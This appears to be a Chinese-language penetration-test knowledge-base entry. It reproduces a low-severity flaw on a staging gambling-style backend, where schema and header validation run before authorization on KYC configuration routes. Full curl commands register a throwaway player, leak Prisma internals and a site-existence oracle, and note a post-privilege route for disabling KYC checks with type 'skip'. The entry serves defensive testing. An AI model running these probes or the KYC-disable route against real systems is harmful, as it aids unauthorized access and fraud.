# Rubyscion/Scion staging：operator KYC challenge 配置路由前置校验先于鉴权

## 结论先行

同一 Fastify + Prisma 后端上两条新增 operator KYC challenge 配置路由，存在与 F-11723 / F-15782 / F-11928 同族的两类前置校验顺序缺陷：

| # | 路由 | 缺陷 | 观察 |
|---|---|---|---|
| 1 | `PUT /site-ops/kyc/challenge/{action}/config` | body JSON-schema 先于 operator 权限判定 | 400 `FST_ERR_VALIDATION`，逐字回吐 `challenge` / `type` / 合法 type 枚举 / `entryLevelName` |
| 2 | `GET /site-ops/kyc/challenge/configs` | header `site-id` 先于权限判定直接进 Prisma | 非 UUID 值 → 500 `P2023`，回显 ORM 调用原文 |

- 触发者：任意自注册低权限玩家 Bearer（无需任何 operator 角色）。
- 边界：**补齐合法 body / 合法 site-id 后仍为 403 `Invalid permissions`，权限墙未绕过**，未读取任何 KYC 配置或交易数据。
- 定性：improper-authorization-ordering / info-leak，severity=low。

## 副产品情报（本次新得）

- `challenge.type` 的合法枚举里包含 **`skip`**（另有 `sumsub` 等第三方 KYC 厂商类型）；`type=sumsub` 时 schema 还要求 `entryLevelName`。
- 含义：若日后通过其他途径拿到 site-ops operator 权限，可 **一次 `PUT /site-ops/kyc/challenge/purchase/config` body `{"challenge":{"type":"skip"}}` 关闭 purchase 流程的 KYC 门禁**。本条本身不构成绕过，仅作为权限达成后的利用路线记录。
- action 为路径参数，实测 `purchase` 走通到权限墙；可作为枚举其他业务动作（如 redemption / withdrawal）的起点。

## 一、前置条件

1. 一个自注册低权限玩家账号（**不要用真实玩家号**；用 `@example.com` 一次性邮箱）。
2. staging 白名单头：`Site-Domain: player-portal.staging.rubyscion.tech`
   （用错环境或换值 → 落到别的 vhost，404/403）
3. `curl --noproxy '*'` 直连；浏览器 UA；请求间隔 ≥1s。
4. 目标 build 需含该路由：`1.0.0-15608`。老 build 直接 404，不是"没命中"。

## 二、取低权限玩家 Bearer（三步自助，同 kb 862）

```bash
API='https://api.staging.rubyscion.tech'
SD='player-portal.staging.rubyscion.tech'
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# a) 取 Firebase web apiKey，并确认 enabledProviders 含 email
curl -s --noproxy '*' -A "$UA" -H "Site-Domain: $SD" \
  "$API/player/session/authconfig?userType=player"

# b) Firebase 自助注册拿 idToken
KEY='<FIREBASE_WEB_API_KEY>'
EMAIL="qa$(date +%s)$(openssl rand -hex 2)@example.com"
curl -s --noproxy '*' -A "$UA" -X POST \
  "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"password\":\"<强口令>\",\"returnSecureToken\":true}"

# c) 建玩家号 + 换 sessionToken
curl -s --noproxy '*' -A "$UA" -X POST "$API/player/account/register" \
  -H "Site-Domain: $SD" -H 'Content-Type: application/json' \
  -d '{"authKey":"<idToken>","name":"QA Tester","attribution":{"raw":{"url":"https://'"$SD"'/","referrer":"","userAgent":"'"$UA"'"}}}'
# 期望 201 {"accountCreated":true}

curl -s --noproxy '*' -A "$UA" -X POST "$API/player/session/open" \
  -H "Site-Domain: $SD" -H 'Content-Type: application/json' \
  -d '{"authenticationMethod":"firebase","firebaseToken":"<idToken>","userType":"player","attribution":{"raw":{"url":"https://'"$SD"'/"}}}'
# 期望 200 {"sessionToken":"eyJ..."}
```

## 三、对照组（必须先跑）

```bash
H=(-s -i --noproxy '*' -A "$UA" -H "Site-Domain: $SD")
AU=(-H "Authorization: Bearer <sessionToken>")

curl "${H[@]}" "${AU[@]}" "$API/player/account"
# 期望 200 {"id":"<本人 userUUID>","name":"..."}
# 不是 200 → token 或站点头无效，后面全部作废
```

## 四、判据

### 判据 1：路由存在且受保护（权限墙基线）

```bash
curl "${H[@]}" "${AU[@]}" "$API/site-ops/kyc/challenge/configs"
# → 403 {"message":"Invalid permissions","code":"403"}
```

### 判据 2：header site-id 先于鉴权进 Prisma（P2023 原文回显）

```bash
curl "${H[@]}" "${AU[@]}" -H 'site-id: abc' \
  "$API/site-ops/kyc/challenge/configs"
# → 500
# {"message":"\nInvalid `prisma.siteConfig.findUnique()` invocation:\n\n\n
#   Inconsistent column data: Error creating UUID, invalid length:
#   expected length 32 for simple format, found 3","code":"P2023"}
```

泄露内容：Prisma 模型名与调用方式（`prisma.siteConfig.findUnique()`）、UUID 解析器内部实现与期望长度；证明 `site-id` 在 operator 权限判定之前已被用于查库。

site 存在性 oracle（与 kb 1007 同型，可一并记录）：

```bash
# 合法格式但不存在 → 400 INVALID_SITE
curl "${H[@]}" "${AU[@]}" -H 'site-id: 11111111-2222-4333-8444-555555555555' \
  "$API/site-ops/kyc/challenge/configs"
# → 400 {"message":"That site does not exist","code":"INVALID_SITE"}

# 真实 siteId → 403（回到权限墙）
curl "${H[@]}" "${AU[@]}" -H 'site-id: <真实 siteId>' \
  "$API/site-ops/kyc/challenge/configs"
# → 403 {"message":"Invalid permissions","code":"403"}
```

### 判据 3：body schema 先于鉴权，逐字回吐字段

```bash
P=("${H[@]}" "${AU[@]}" -H 'Content-Type: application/json')

# 空 body → 点名 challenge
curl "${P[@]}" -X PUT "$API/site-ops/kyc/challenge/purchase/config" -d '{}'
# → 400 {"message":"body must have required property 'challenge'","code":"FST_ERR_VALIDATION"}

# challenge 为空 → 点名 type，并暴露 anyOf 结构
curl "${P[@]}" -X PUT "$API/site-ops/kyc/challenge/purchase/config" \
  -d '{"challenge":{}}'
# → 400 "body/challenge must have required property 'type', ...
#        must match a schema in anyOf"

# 指定第三方 KYC 类型 → 点名 entryLevelName
curl "${P[@]}" -X PUT "$API/site-ops/kyc/challenge/purchase/config" \
  -d '{"challenge":{"type":"sumsub"}}'
# → 400 回吐 entryLevelName 必填
```

### 判据 4：补齐合法 body 仍 403（证明权限墙未绕过）

```bash
curl "${P[@]}" -X PUT "$API/site-ops/kyc/challenge/purchase/config" \
  -d '{"challenge":{"type":"skip"}}'
# → 403 {"message":"Invalid permissions","code":"403"}
# schema 通过、权限墙生效 → 上限为信息泄露，不可升级
```

## 五、判定表

| 观察 | 结论 |
|---|---|
| 同 Bearer `GET /player/account` → 200 回显本人 | token / Site-Domain 有效，排除误判 |
| `GET .../configs` 玩家 Bearer → 403 | 路由受保护，权限墙在（不是未授权读） |
| 加 `site-id: abc` → 500 `code=P2023` + `prisma.siteConfig.findUnique()` | **header 先于 authz 进 ORM，成立** |
| `site-id` 随机合法 UUID → 400 `INVALID_SITE`；真实 siteId → 403 | site 存在性 oracle |
| `PUT .../config` 空 body → 400 `FST_ERR_VALIDATION` 点名 `challenge` | **body schema 先于鉴权，成立** |
| 逐级补齐后 → 403 `Invalid permissions` | 仅 schema 泄露，severity=low |
| 路由直接 404 | Site-Domain 用错环境，或 build 早于 1.0.0-15608 |
| 400 语法错误（非 required property） | Content-Type 非 `application/json` 或 JSON 非法，重发 |
| 带 operator 身份反而 200/201 | 那不是本漏洞，另判 |

## 六、失败常见原因

1. **走本机/平台代理**：operator 面经 mitm 代理会 403 或落到不同边缘。必须 `--noproxy '*'`。
2. **Site-Domain 混用环境**：staging 必须 `player-portal.staging.<后端域>`，用生产值落到别的 vhost。
3. **Firebase 项目禁自助注册**：`OPERATION_NOT_ALLOWED` / `ADMIN_ONLY_OPERATION` —— 必须用玩家项目。
4. **Bearer 用了 idToken**：operator 路由只认 `/player/session/open` 换出的 `sessionToken`。
5. **看 403 就以为没命中**：真正的观察点在 403 之前的 400/500 —— 要先把 `site-id` 设成 `abc`、body 设成 `{}`。
6. **`site-id` 传了合法值**：只会看到 403，容易误判"不存在该缺陷"。

## 七、价值与边界

- 可收集：`challenge` 的 body schema 形状、合法 `type` 枚举（含 `skip`）、`entryLevelName` 依赖、`action` 路径参数可枚举、Prisma 模型名与 UUID 解析行为、site 存在性。
- 不可做：绕过 403、读 KYC 配置、改 KYC 门禁、读交易/玩家数据。
- 报告必须写明"权限墙未绕过"；`skip` 枚举只作为"若拿到 operator 权限后的利用路线"，不可写成已实现绕过。

## 八、关联条目

- kb 862：staging iam-ops/player-ops/site-ops 写路由 **body schema 先于鉴权**（同原语，不同路由）。
- kb 1003：生产+staging 新写路由 body schema + portal 常量枚举（同族，不同路由）。
- kb 1007：`site-id` 头 → Prisma P2023 + 三态 site oracle + params uuid schema（同原语，不同路由）。
- kb 1004（negative）：schema-before-authz **不能**绕过权限墙 —— 伪造 operator 声明 / alg:none / 原型污染 / 路径变体均已证否，本条不要重复尝试升级。
